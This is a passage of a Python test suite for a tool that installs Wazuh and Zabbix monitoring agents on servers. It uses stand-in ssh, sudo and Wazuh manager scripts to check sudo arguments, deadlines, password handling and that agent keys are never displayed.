            key = base64.b64encode(f"007 {name} any {'0' * 64}".encode()).decode()
            r = subprocess.run(["bash", "-c", 'source "$1"; key_is_for "$2" "$3"', "-",
                                str(self.root / "scripts" / "scan-install.sh"), key, name])
            return len(key), r.returncode
        self.assertEqual(ok(309), (512, 0))
        self.assertEqual(ok(312), (516, 1))

    def test_the_program_on_the_target_starts_sudo_with_the_setup_and_only_its_values(self):
        # run as the target's shell runs it: sudo (a stand-in that keeps its arguments) gets the setup of this folder
        tbin = self.root / "tbin"
        tbin.mkdir()
        for name in ("bash", "sh", "base64", "gzip", "gunzip", "env", "id", "cat", "printf"):
            (tbin / name).symlink_to(shutil.which(name))
        (tbin / "sudo").write_text("#!" + shutil.which("bash") + '\nfor a in "$@"; do printf "%s\\0" "$a"; done > "$ARGS"\nexit 1\n')
        (tbin / "sudo").chmod(0o755)
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace(
            '> "$d/wrapper.sh"; exit 1\n',
            '> "$d/wrapper.sh"; ARGS="$d/sudo.args" PATH="$d/tbin" bash -c "$c" < /dev/null; exit 1\n'))
        self.run_it()
        args = (self.root / "sudo.args").read_text().split("\0")[:-1]
        self.assertEqual(args[:4], ["-k", "-n", "--", "/usr/bin/env"])
        self.assertEqual(args[4:9], ["-i", "PATH=/usr/sbin:/usr/bin:/sbin:/bin", "HOME=/root", "LC_ALL=C", "WAZUH_VERSION=4.14.9"])
        self.assertIn("KIZ_FROM_PC=1", args)
        self.assertIn(f"KIZ_SUDO_USER={pwd.getpwuid(os.getuid()).pw_name}", args)
        self.assertRegex(next(a for a in args if a.startswith("KIZ_NONCE=")), r"^KIZ_NONCE=[0-9a-f]{32}$")
        self.assertEqual(args[-3:-1], ["/bin/bash", "-c"])
        self.assertEqual(bash_program(args[-1]), bash_program((self.root / "scripts" / "wazuh-agent-setup.sh").read_text()))

    def test_kiz_server_s_address_and_the_pins_are_taken_in_every_letter_and_digit(self):
        # the checks of their form take any letter (a-z) and hex digit (0-9a-f), not only some
        self.root_says('echo "kiz-configured $n";')
        (self.root / "versions.env").write_text(
            "WAZUH_VERSION=4.14.9\n" + ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS.replace("a" * 64, "f" * 64))
        r = self.run_it(SSH_G_HOST="zz.example")
        self.assertEqual(r.returncode, 0, r.stderr)
        _, env = self.sent()
        self.assertEqual(env["WAZUH_MANAGER"], "zz.example")
        self.assertEqual(env["BETTERLEAKS_SHA256_LINUX_X64"], "f" * 64)

    def test_the_setup_s_own_lines_are_shown_and_both_agents_are_said(self):
        self.root_says('echo "unpacking wazuh-agent"; printf "a\\033[31mred\\n"; echo "kiz-configured $n";')
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("unpacking wazuh-agent\n", r.stderr)
        self.assertIn("a[31mred\n", r.stderr)          # what a terminal would act on is taken out
        self.assertIn("batch01: Wazuh agent: configured, connected to kiz server", r.stderr)
        self.assertIn("batch01: kiz agent: configured, waiting for its first report", r.stderr)

    def test_a_setup_that_stops_before_it_is_ready_gets_no_key(self):
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace(
            '> "$d/wrapper.sh"; exit 1\n',
            '> "$d/wrapper.sh"; n="$(sed -n "s/.*KIZ_NONCE=\\([0-9a-f]\\{32\\}\\).*/\\1/p" "$d/wrapper.sh" | head -n 1)"; '
            'echo "kiz-root $n"; echo "this server has no systemd"; exit 1\n'))
        r = self.run_it()
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("this server has no systemd\n", r.stderr)
        self.assertIn("the setup on batch01 stopped before it took the key", r.stderr)
        self.assertNotIn("agent-key --print", (self.root / "server.log").read_text())

    def test_a_setup_stopped_at_its_deadline_or_failing_says_so_once_with_how_to_try_again(self):
        for said, rc, env, want in (('echo "kiz-configured $n"; exec >&- 2>&-; sleep 60;', "0", {"KIZ_SETUP_SECONDS": "3"},
                                     "did not end within 3 s, so kiz closed its connection"),
                                    ("", "5", {}, "the setup on batch01 stopped (exit 5")):
            with self.subTest(want=want):
                self.setUp()
                self.root_says(said)
                start = time.time()
                r = self.run_it(SETUP_RC=rc, **env)
                self.assertLess(time.time() - start, 30)
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertIn(want, r.stderr)
                self.assertEqual(r.stderr.count("ERROR:"), 1, r.stderr)
                # the last it says: nothing after it (no other step ran)
                self.assertTrue(r.stderr.endswith("    To try batch01 again, on this PC in the kiz folder:\n      ./kiz scan batch01\n"),
                                r.stderr)

    def test_a_silent_setup_is_stopped_at_its_deadline_not_half_an_hour_later(self):
        # a deadline shorter than the 30 minutes one silent read may wait
        self.root_says('echo "kiz-configured $n"; exec 2>&-; sleep 60;')
        start = time.time()
        r = self.run_it(KIZ_SETUP_SECONDS="3")
        self.assertLess(time.time() - start, 30)
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("did not end within 3 s", r.stderr)

    def stop_later(self, p):
        """Ends <p>'s process group and reaps it after the test, whatever the test did (it runs in its own session)."""
        def stop():
            if p.poll() is None:
                try:
                    os.killpg(p.pid, signal.SIGKILL)
                except ProcessLookupError:
                    pass
                p.wait(timeout=20)
        self.addCleanup(stop)

    def test_its_folder_goes_whether_it_ends_or_is_stopped(self):
        tmp = self.root / "tmpdir"
        tmp.mkdir()
        self.run_it(TMPDIR=str(tmp))                          # ends (sudo refused, in the stand-in)
        self.assertEqual(list(tmp.iterdir()), [])
        # stopped (Ctrl+C, TERM) while the setup runs: exit 130, its folder gone
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace('> "$d/wrapper.sh"; exit 1\n',
                                               '> "$d/wrapper.sh"; echo up > "$d/up"; exec sleep 30\n'))
        e = {k: v for k, v in os.environ.items() if k != "KIZ_SERVER"}
        e.update(PATH=f"{self.root / 'bin'}:{os.environ['PATH']}", TMPDIR=str(tmp))
        p = subprocess.Popen([str(self.root / "scripts" / "scan-install.sh"), "batch01", "batch01.example", "/x/c"],
                             stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=e,
                             start_new_session=True)
        self.stop_later(p)
        for _ in range(100):
            if (self.root / "up").exists():
                break
            time.sleep(0.1)
        p.terminate()
        self.assertEqual(p.wait(timeout=20), 130)
        self.assertEqual(list(tmp.iterdir()), [])

    def start_asking(self, tty):
        """A run on a target whose sudo asks for a password, with <tty> as its terminal."""
        asks = "sudo=asks\\npm=apt\\ninstalled=\\nreach=ok\\nfree=/var 9999999\\nfree=/opt 9999999\\n"
        e = {k: v for k, v in os.environ.items() if k != "KIZ_SERVER"}
        e.update(PATH=f"{self.root / 'bin'}:{os.environ['PATH']}", FACTS=asks, KIZ_TTY=tty)
        p = subprocess.Popen([str(self.root / "scripts" / "scan-install.sh"), "batch01", "batch01.example", "/x/c"],
                             stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=e,
                             start_new_session=True)
        self.stop_later(p)
        return p

    def asked_for_the_password(self):
        """A run that has just asked for the sudo password, and its terminal."""
        import pty
        master, slave = pty.openpty()
        self.addCleanup(os.close, master)
        self.addCleanup(os.close, slave)
        p = self.start_asking(os.ttyname(slave))
        seen = b""
        end = time.time() + 20
        while b"sudo password" not in seen and time.time() < end:
            r, _, _ = select.select([master], [], [], 0.2)
            if r:
                seen += os.read(master, 1024)
        self.assertIn(b"sudo password of admin on batch01", seen)
        return p, master

    def test_stopped_while_the_password_is_asked_it_ends_130(self):
        p, _ = self.asked_for_the_password()
        p.terminate()
        self.assertEqual(p.wait(timeout=20), 130)

    def test_stopped_just_as_the_password_is_asked_it_ends_130(self):
        # bash leaves a signal that comes just before read waits until read ends: CI on main failed on it once. The
        # stand-in for stty, the last program before the question, sends it at a slightly different time in each run
        import pty
        from concurrent.futures import ThreadPoolExecutor
        (self.root / "bin" / "stty").write_text(
            '#!/usr/bin/env bash\n[[ "$1" == -echo ]] || exit 0\n'
            '( for (( i = 0; i < RANDOM % 400; i++ )); do :; done; kill -TERM "$PPID" ) &\n')
        (self.root / "bin" / "stty").chmod(0o755)

        def stopped(_):
            master, slave = pty.openpty()
            try:
                p = self.start_asking(os.ttyname(slave))
                try:
                    return p.wait(timeout=10)
                except subprocess.TimeoutExpired:
                    return "still waits for the password"
            finally:
                os.close(master)
                os.close(slave)
        with ThreadPoolExecutor(8) as ex:
            self.assertEqual(set(ex.map(stopped, range(160))), {130})

    def test_a_password_typed_slowly_is_taken_whole(self):
        from unittest import mock
        self.root_says()
        # names the script uses, exported by the user's shell: a password read into one would go to every program it runs
        with mock.patch.dict(os.environ, {"p": "old", "more": "old"}):
            p, terminal = self.asked_for_the_password()
        for piece in (b"two wo", b"rds\n"):
            time.sleep(1.3)   # past the end of a read of one second
            os.write(terminal, piece)
        p.wait(timeout=30)
        self.assertEqual((self.root / "got").read_text().splitlines()[0], "two words")
        self.assertFalse("two words" in (self.root / "ssh.env").read_text(),   # no assertNotIn: it prints the environment
                         "ssh got the password in its environment")

    def test_ssh_of_the_setup_is_asked_to_stop_before_it_is_made_to(self):
        # TERM first, and time to end on it (its session there ends cleanly); KILL only for one that does not
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace(
            '> "$d/wrapper.sh"; exit 1\n',
            '> "$d/wrapper.sh"; trap \'sleep 1; echo clean > "$d/ended"; exit 0\' TERM; echo kiz-root wrong; '
            'while :; do sleep 0.1; done\n'))
        r = self.run_it(KIZ_SUDO_SECONDS="2")
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertEqual((self.root / "ended").read_text(), "clean\n")

class ScanListTest(unittest.TestCase):
    """./kiz scan alone: the list is made on kiz server, which is told where the user is (for the check command)."""

    def run_list(self, **env_more):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d) / "kiz"
            (root / "scripts").mkdir(parents=True)
            shutil.copy(REPO / "scripts" / "scan.sh", root / "scripts" / "scan.sh")
            copy_ui_lib(root)
            # kiz server stand-in: its agent list ($AGENTS, else it does not answer) and the outdated agents
            (root / "scripts" / "on-server.sh").write_text(
                '#!/usr/bin/env bash\nhere="$(dirname "$0")/.."\n'
                'if [[ "$*" == *agent_control* ]]; then [[ -n "${AGENTS:-}" ]] || exit 1; echo "$AGENTS"; exit 0; fi\n'
                'if [[ "$*" == *agent_upgrade* ]]; then echo "002   app01   Wazuh v4.14.8"; exit 0; fi\n'
                'if [[ "$*" == *zabbix-hosts* ]]; then printf "zabbix\\tapp01\\tavailable\\nzabbix-hosts: complete\\n"; exit 0; fi\n'
                # grep's answer as the manager prints it; FILEBEAT=down: no manager, which docker also says with exit 1
                'if [[ "$*" == *filebeat.yml* ]]; then f="${FILEBEAT:-0}"; [[ "$f" == down ]] && exit 1; echo "kiz-grep=$f"; exit 0; fi\n'
                'printf "%s\\n" "$*" >> "$here/calls"\ncat > "$here/stdin"\n')
            (root / "scripts" / "on-server.sh").chmod(0o755)
            env = {k: v for k, v in {**os.environ, "KIZ_SERVER": None, **env_more}.items() if v is not None}
            subprocess.run([str(root / "scripts" / "scan.sh")], env=env, capture_output=True, text=True, timeout=30)
            self.stdin = (root / "stdin").read_text()
            return (root / "calls").read_text()

    def test_the_agent_list_and_the_outdated_agents_both_go_to_the_list(self):
        self.run_list(AGENTS="   ID: 002, Name: app01, IP: any, Active")
        self.assertIn("Name: app01", self.stdin)
        self.assertIn("002   app01   Wazuh v4.14.8", self.stdin)
        self.assertIn("zabbix\tapp01\tavailable", self.stdin)               # and the Zabbix agents

    def test_whether_kizs_filter_is_in_filebeat_goes_to_the_list(self):
        self.run_list(AGENTS="   ID: 002, Name: app01, IP: any, Active")
        self.assertIn("kiz-filebeat: ok", self.stdin)
        self.run_list(AGENTS="   ID: 002, Name: app01, IP: any, Active", FILEBEAT="1")      # grep: not found
        self.assertIn("kiz-filebeat: missing", self.stdin)
        self.run_list(AGENTS="   ID: 002, Name: app01, IP: any, Active", FILEBEAT="down")   # exit 1, like grep's
        self.assertIn("kiz-filebeat: unknown", self.stdin)

    def test_from_a_pc_kiz_server_is_checked_with_kiz_server_status(self):
        self.assertIn("--from-pc", self.run_list(KIZ_SERVER="kiz"))

    def test_on_kiz_server_itself_with_kiz_status(self):
        self.assertNotIn("--from-pc", self.run_list())


class AgentKeyScriptTest(unittest.TestCase):
    """scripts/agent-key.sh: the key the target servers' Zabbix agents register with (KIZ_ZABBIX_AGENT_PSK).

    env (./kiz install, ./kiz update): made in .env when missing, never printed. --print: for a pipe only (what
    --copy on a PC asks kiz server for). --copy: onto this machine's clipboard, to paste on the target.
    """

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "agent-key.sh", self.root / "scripts" / "agent-key.sh")
        copy_ui_lib(self.root)
        self.env_file = self.root / ".env"
        self.env_file.write_text("ZBX_DB_PASSWORD=Other-Secret-1\n")
        self.env_file.chmod(0o600)

    def run_it(self, *args):
        return subprocess.run([str(self.root / "scripts" / "agent-key.sh"), *args], capture_output=True, text=True,
                              cwd=tempfile.gettempdir(), timeout=30)

    def key(self):
        return dict(l.split("=", 1) for l in self.env_file.read_text().splitlines())["KIZ_ZABBIX_AGENT_PSK"]

    def test_env_makes_a_key_zabbix_takes_and_never_shows_it(self):
        r = self.run_it("env")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertRegex(self.key(), r"^[0-9a-f]{64}$")                   # 256 bits, hex (Zabbix: 32+ hex digits)
        self.assertNotIn(self.key(), r.stdout + r.stderr)
        self.assertEqual(self.env_file.stat().st_mode & 0o777, 0o600)
        self.assertIn("ZBX_DB_PASSWORD=Other-Secret-1", self.env_file.read_text())

    def test_env_keeps_the_key_the_agents_already_have(self):
        self.run_it("env")
        before = self.key()
        self.run_it("env")
        self.assertEqual(self.key(), before)

    def test_env_makes_kiz_servers_own_agent_a_key_of_its_own_and_keeps_it(self):
        # an .env from before has the targets' key only: ./kiz update adds the other and keeps the targets'
        self.env_file.write_text("ZBX_DB_PASSWORD=Other-Secret-1\nKIZ_ZABBIX_AGENT_PSK=" + "c" * 64 + "\n")
        r = self.run_it("env")
        self.assertEqual(r.returncode, 0, r.stderr)
        env = dict(l.split("=", 1) for l in self.env_file.read_text().splitlines())
        self.assertEqual(env["KIZ_ZABBIX_AGENT_PSK"], "c" * 64)
        self.assertRegex(env["KIZ_ZABBIX_SELF_PSK"], r"^[0-9a-f]{64}$")
        self.assertNotIn(env["KIZ_ZABBIX_SELF_PSK"], r.stdout + r.stderr)
        self.assertEqual(self.env_file.stat().st_mode & 0o777, 0o600)
        self.run_it("env")
        again = dict(l.split("=", 1) for l in self.env_file.read_text().splitlines())
        self.assertEqual(again["KIZ_ZABBIX_SELF_PSK"], env["KIZ_ZABBIX_SELF_PSK"])
        self.env_file.write_text("KIZ_ZABBIX_AGENT_PSK=" + "c" * 64 + "\nKIZ_ZABBIX_SELF_PSK=BAD\n")
        r = self.run_it("env")
        self.assertIn("KIZ_ZABBIX_SELF_PSK in .env was not a key Zabbix takes", r.stderr)
        self.assertRegex(dict(l.split("=", 1) for l in self.env_file.read_text().splitlines())["KIZ_ZABBIX_SELF_PSK"],
                         r"^[0-9a-f]{64}$")

    def test_env_gives_kiz_servers_own_agent_a_new_key_when_it_is_the_targets_key(self):
        # a copied line: bootstrap refuses it (a target could send as kiz server), so ./kiz update must change it
        self.env_file.write_text("KIZ_ZABBIX_AGENT_PSK=" + "c" * 64 + "\nKIZ_ZABBIX_SELF_PSK=" + "c" * 64 + "\n")
        r = self.run_it("env")
        self.assertEqual(r.returncode, 0, r.stderr)
        env = dict(l.split("=", 1) for l in self.env_file.read_text().splitlines())
        self.assertEqual(env["KIZ_ZABBIX_AGENT_PSK"], "c" * 64)                  # the targets keep theirs
        self.assertRegex(env["KIZ_ZABBIX_SELF_PSK"], r"^[0-9a-f]{64}$")
        self.assertNotEqual(env["KIZ_ZABBIX_SELF_PSK"], "c" * 64)
        self.assertIn("KIZ_ZABBIX_SELF_PSK in .env was the targets' key", r.stderr)
        self.assertNotIn("c" * 64, r.stdout + r.stderr)

    def test_env_makes_a_new_key_in_place_of_one_zabbix_refuses(self):
        # ./kiz update stopped on it ("must be 32 to 512 hex digits") and said to run ./kiz update again.
        # Zabbix takes whole bytes only: an odd number of digits is no key either (CodeRabbit, PR #2)
        for bad in ("NOT-A-KEY", "a" * 33, "a" * 514, "a" * 30):
            with self.subTest(bad=len(bad)):
                self.env_file.write_text(f"ZBX_DB_PASSWORD=Other-Secret-1\nKIZ_ZABBIX_AGENT_PSK={bad}\n")
                r = self.run_it("env")
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertRegex(self.key(), r"^[0-9a-f]{64}$")
                self.assertIn("was not a key Zabbix takes", r.stderr)
                self.assertNotIn(bad, r.stderr)                          # the old value is not shown either

    def test_env_keeps_a_key_of_the_longest_length_zabbix_takes(self):
        # macOS's regex counts at most 255 repeats: {32,512} would refuse every key there
        self.env_file.write_text("ZBX_DB_PASSWORD=Other-Secret-1\nKIZ_ZABBIX_AGENT_PSK=" + "ab" * 256 + "\n")
        self.assertEqual(self.run_it("env").returncode, 0)
        self.assertEqual(self.key(), "ab" * 256)

    def clip(self, **env_more):
        bin_ = Path(self.tmp.name) / "bin"
        bin_.mkdir(exist_ok=True)
        (bin_ / "clip.exe").write_text(f'#!/usr/bin/env bash\ncat > {bin_}/clipboard\n')
        (bin_ / "clip.exe").chmod(0o755)
        # Windows' clipboard, read back (Get-Clipboard ends the text with CRLF)
        (bin_ / "powershell.exe").write_text(f'#!/usr/bin/env bash\n[[ "$*" == *Get-Clipboard* ]] && '
                                             f'{{ cat {bin_}/clipboard; printf "\\r\\n"; }}\n')
        (bin_ / "powershell.exe").chmod(0o755)
        if env_more.get("NO_READBACK"):                                     # PowerShell that cannot read it
            (bin_ / "powershell.exe").write_text("#!/usr/bin/env bash\nexit 1\n")
        env = {**os.environ, "PATH": f"{bin_}:{os.environ['PATH']}", **env_more}
        r = subprocess.run([str(self.pc() / "scripts" / "agent-key.sh"), "--copy", "zabbix", "app01"],
                           capture_output=True, text=True, cwd=tempfile.gettempdir(), timeout=30, env=env)
        return r, bin_ / "clipboard"

    ZKEY = "ab" * 32   # app01's own Zabbix key, as kiz server gives it

    def pc(self):
        """A PC's kiz folder (no .env): kiz server gives the key (scripts/on-server.sh)."""
        pc = Path(self.tmp.name) / "pc"
        if not pc.exists():
            (pc / "scripts").mkdir(parents=True)
            shutil.copy(REPO / "scripts" / "agent-key.sh", pc / "scripts" / "agent-key.sh")
            copy_ui_lib(pc)
            (pc / "scripts" / "on-server.sh").write_text(
                '#!/usr/bin/env bash\n[[ "$*" == "./kiz agent-key --print zabbix app01" ]] && echo ' + self.ZKEY + '\n')
            (pc / "scripts" / "on-server.sh").chmod(0o755)
        return pc

    def test_copy_puts_the_key_on_this_pcs_clipboard_and_never_shows_it(self):
        # pasted on the target, where the line asks for it: nothing is written to the target from here
        self.run_it("env")
        r, board = self.clip()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(board.read_text().strip(), self.ZKEY)
        self.assertNotIn(self.ZKEY, r.stdout + r.stderr)
        self.assertIn("clipboard", r.stdout + r.stderr)

    def test_the_key_leaves_the_clipboard_after_a_while(self):
        # the same key for every server, left on a clipboard (and in Windows' clipboard history)
        self.run_it("env")
        r, board = self.clip(KIZ_CLIPBOARD_SECONDS="1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("in 1 seconds if it still holds the key", r.stdout)
        self.assertIn("Win+V", r.stdout)                                   # what kiz cannot clear
        for _ in range(50):
            if board.read_text() == "":
                break
            time.sleep(0.1)
        self.assertEqual(board.read_text(), "")

    def test_the_wait_is_long_enough_for_ssh_and_sudo(self):
        self.run_it("env")
        r, _ = self.clip()
        self.assertIn("in 180 seconds", r.stdout)                            # copy, ssh, sudo's password, paste
        r, _ = self.clip(KIZ_CLIPBOARD_SECONDS="soon")                       # not a number: the usual wait
        self.assertIn("in 180 seconds", r.stdout)

    def test_a_clipboard_kiz_cannot_read_back_is_not_said_to_be_cleared(self):
        self.run_it("env")
        r, _ = self.clip(KIZ_CLIPBOARD_SECONDS="1", NO_READBACK="1")
        self.assertNotIn("kiz clears", r.stdout)
        self.assertIn("clear it yourself after pasting", r.stdout)

    def test_closing_the_terminal_does_not_stop_the_clearing(self):
        self.run_it("env")
        bin_ = Path(self.tmp.name) / "bin"
        r, board = self.clip(KIZ_CLIPBOARD_SECONDS="2")
        # only this test's own script (its path is in this test's temporary folder): never anyone else's process
        out = subprocess.run(["pgrep", "-f", str(self.pc() / "scripts" / "agent-key.sh")], capture_output=True,
                             text=True).stdout.split()
        for pid in out:
            try:
                os.kill(int(pid), 1)                                      # SIGHUP: the terminal went away
            except ProcessLookupError:
                pass
        time.sleep(3.5)
        self.assertEqual(board.read_text(), "")

    def test_something_else_copied_since_is_left_on_the_clipboard(self):
        self.run_it("env")
        r, board = self.clip(KIZ_CLIPBOARD_SECONDS="1")
        board.write_text("the user's own text")
        time.sleep(2.5)
        self.assertEqual(board.read_text(), "the user's own text")

    def test_without_a_clipboard_it_says_so_and_what_to_do(self):
        self.run_it("env")
        bin_ = Path(self.tmp.name) / "bare"          # this machine's own tools, none of the clipboard commands
        bin_.mkdir()
        for tool in ("bash", "dirname", "hostname", "cat", "sed", "grep", "awk", "tr", "head", "env", "mktemp", "rm"):
            (bin_ / tool).symlink_to(shutil.which(tool))
        env = {"PATH": str(bin_), "HOME": self.tmp.name}
        r = subprocess.run([str(bin_ / "bash"), str(self.pc() / "scripts" / "agent-key.sh"), "--copy", "zabbix", "app01"],
                           capture_output=True, text=True, cwd=tempfile.gettempdir(), timeout=30, env=env)
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn(self.ZKEY, r.stdout + r.stderr)
        self.assertIn("clipboard", r.stderr)



# kiz server's Wazuh manager stand-in for ./kiz exec -T wazuh.manager <command>: the agents are lines
# "<id> <name> <64 hex>" in manager/keys, and kiz's record (/var/ossec/etc/kiz-keyed) is manager/kiz-keyed
FAKE_MANAGER = r'''#!/usr/bin/env bash
st="$(dirname "$0")/manager"
printf '%s\n' "$*" >> "$st/calls"
# docker compose port: where the host publishes 1515 ($PORT_1515), ":0" when it does not
if [[ "$1" == port ]]; then [[ -n "${PORT_FAIL:-}" ]] && exit 1; echo "${PORT_1515-:0}"; exit 0; fi
[[ "$1 $2 $3" == "exec -T wazuh.manager" ]] || exit 99
shift 3
case "$1" in
  /var/ossec/bin/agent_control)
    [[ -n "${MANAGER_FAIL:-}" ]] && exit 1
    echo "Wazuh agent_control. List of available agents:"
    echo "   ID: 000, Name: wazuh.manager (server), IP: 127.0.0.1, Active/Local"
    while read -r id name hex; do echo "   ID: $id, Name: $name, IP: any, Never connected"; done < "$st/keys" ;;
  /var/ossec/bin/manage_agents)
    case "$2" in
      -a) [[ -n "${ADD_FAIL:-}" ]] && { echo "ERROR: could not add"; exit 1; }
          n="$(cat "$st/next")"; echo $((n + 1)) > "$st/next"; id="$(printf %03d "$n")"
          echo "$id $5 $(openssl rand -hex 32)" >> "$st/keys"; echo "Agent added with ID $id." ;;
      -r) [[ "$3" == "${REMOVE_FAIL:-}" ]] && { echo "ERROR: could not remove"; exit 1; }
          grep -v "^$3 " "$st/keys" > "$st/keys.new" || true; mv "$st/keys.new" "$st/keys"; echo "Agent '$3' removed." ;;
      -j) # right after an add, Wazuh at times does not know the ID yet (2 of 25 on 4.14.10, 2027-01-01): KEY_LATE times
          asked="$(grep -c "manage_agents -j" "$st/calls")"
          (( asked <= ${KEY_LATE:-0} )) && { echo "{\"error\":70,\"message\":\"Invalid ID '$4' given. ID is not present\"}"; exit 1; }
          line="$(grep "^$4 " "$st/keys")" || { echo '{"error":1,"message":"Invalid agent ID"}'; exit 0; }
          read -r id name hex ip <<< "$line"
          [[ -n "${BAD_KEY:-}" ]] && hex="$BAD_KEY"
          printf '{"error":0,"data":"%s"}\n' "$(printf '%s %s %s %s' "$id" "$name" "${ip:-any}" "$hex" | base64 -w0)" ;;
    esac ;;
  sh) shift; args=()
      [[ -n "${MANAGER_FAIL:-}" ]] && exit 1
      # CLOSED_FAIL: only the check of the running settings fails (docker exec says it with 1, like "not closed")
      [[ -n "${CLOSED_FAIL:-}" && "$*" == *remote_enrollment* ]] && exit 1
      # the manager's client.keys ("<id> <name> <ip> <key>") from the stand-in's list, and its running settings
      while read -r id name hex ip; do echo "$id $name ${ip:-any} $hex"; done < "$st/keys" > "$st/client.keys"
      printf '%b' "${OSSEC_CONF-<ossec_config>\n  <auth>\n    <remote_enrollment>no</remote_enrollment>\n  </auth>\n</ossec_config>\n}" > "$st/ossec.conf"
      for a in "$@"; do
        case "$a" in
          /var/ossec/etc/kiz-keyed) a="$st/kiz-keyed" ;;
          /var/ossec/etc/client.keys) a="$st/client.keys" ;;
          /var/ossec/etc/ossec.conf) a="$st/ossec.conf" ;;
        esac
        args+=("$a")
      done
      exec sh "${args[@]}" ;;
  *) exit 98 ;;
esac
'''


class AgentKeyWazuhTest(unittest.TestCase):
    """./kiz agent-key --copy|--print wazuh <name>: the Wazuh key of one agent, made on kiz server's manager.

    An agent registered through the open port 1515 (no password) may be someone else's: kiz hands out keys only of
    agents it made itself (its record in the manager's volume), and makes the others again. The key goes to a pipe
    or a clipboard only, never to a screen, an argument or a log.
    """

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        shutil.copy(REPO / "scripts" / "agent-key.sh", self.root / "scripts" / "agent-key.sh")
        copy_ui_lib(self.root)
        (self.root / ".env").write_text("KIZ_ZABBIX_AGENT_PSK=" + "ab" * 32 + "\n")    # this machine is kiz server
        (self.root / "kiz").write_text(FAKE_MANAGER)
        (self.root / "kiz").chmod(0o755)
        self.st = self.root / "manager"
        self.st.mkdir()
        (self.st / "keys").write_text("")
        (self.st / "next").write_text("1")

    def run_it(self, *args, **env_more):
        return subprocess.run([str(self.root / "scripts" / "agent-key.sh"), *args], capture_output=True, text=True,
                              cwd=tempfile.gettempdir(), timeout=30, env={**os.environ, **env_more})

    def agents(self):
        return {l.split()[1]: (l.split()[0], l.split()[2]) for l in (self.st / "keys").read_text().splitlines()}

    def calls(self):
        f = self.st / "calls"
        return f.read_text() if f.exists() else ""

    def decoded(self, out):
        import base64
        return base64.b64decode(out.strip()).decode()

    def record(self, id_, name, hexkey):
        """kiz's record of an agent it made: its name and the sha256 of its client.keys line"""
        import hashlib
        (self.st / "kiz-keyed").mkdir(exist_ok=True)
        digest = hashlib.sha256(f"{id_} {name} any {hexkey}\n".encode()).hexdigest()
        (self.st / "kiz-keyed" / id_).write_text(f"{name} {digest}\n")
        return f"{name} {digest}\n"

    def test_a_missing_agent_is_made_recorded_and_its_key_printed(self):
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(r.returncode, 0, r.stderr)
        id_, hexkey = self.agents()["app01"]
        self.assertEqual(self.decoded(r.stdout), f"{id_} app01 any {hexkey}")       # a client.keys line
        self.assertIn("added the agent app01 (ID 001)", r.stderr)
        # the key's hash, not the key: the record says which key kiz handed out
        self.assertEqual((self.st / "kiz-keyed" / id_).read_text(), self.record(id_, "app01", hexkey))
        self.assertIn("manage_agents -a any -n app01", self.calls())

    def test_a_key_the_manager_does_not_know_at_once_is_asked_for_again(self):
        r = self.run_it("--print", "wazuh", "app01", KEY_LATE="2")
        self.assertEqual(r.returncode, 0, r.stderr)
        id_, hexkey = self.agents()["app01"]
        self.assertEqual(self.decoded(r.stdout), f"{id_} app01 any {hexkey}")
        self.assertEqual(self.calls().count("manage_agents -a"), 1)

    def test_a_key_the_manager_never_gives_stops(self):
        (self.root / "bin").mkdir()
        (self.root / "bin" / "sleep").write_text("#!/bin/sh\n")
        (self.root / "bin" / "sleep").chmod(0o755)
        r = self.run_it("--print", "wazuh", "app01", KEY_LATE="1000", PATH=f"{self.root / 'bin'}:{os.environ['PATH']}")
        self.assertEqual(r.returncode, 1)
        self.assertEqual(r.stdout, "")
        self.assertIn("did not give the key of app01 (ID 001)", r.stderr)

    def test_an_agent_kiz_made_keeps_its_key(self):
        first = self.run_it("--print", "wazuh", "app01")
        again = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(again.returncode, 0, again.stderr)
        self.assertEqual(again.stdout, first.stdout)
        self.assertEqual(self.calls().count("manage_agents -a"), 1)
        self.assertIn("the key kiz made for app01 (ID 001)", again.stderr)

    def test_an_agent_kiz_did_not_make_is_made_again(self):
        # registered through the open 1515 without a password: whoever registered it holds that key
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
        (self.st / "next").write_text("2")
        r = self.run_it("--print", "wazuh", "app01")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("manage_agents -r 001", self.calls())
        id_, hexkey = self.agents()["app01"]
        self.assertEqual(id_, "002")
        self.assertNotEqual(hexkey, "cd" * 32)
        self.assertEqual(self.decoded(r.stdout), f"002 app01 any {hexkey}")
        self.assertIn("was not registered with a key from kiz", r.stderr)
        self.assertIn("ID 002", r.stderr)

    def test_with_keep_others_a_registration_kiz_did_not_make_stops_it_and_stays(self):
        # ./kiz scan asks so (decision 75., 1-A): one that appeared after its first check is not replaced either
        (self.st / "keys").write_text("001 app01 " + "cd" * 32 + "\n")
        (self.st / "next").write_text("2")
        r = self.run_it("--print", "wazuh", "app01", "--keep-others")
        self.assertEqual(r.returncode, 3, r.stderr)
        self.assertEqual(r.stdout, "")
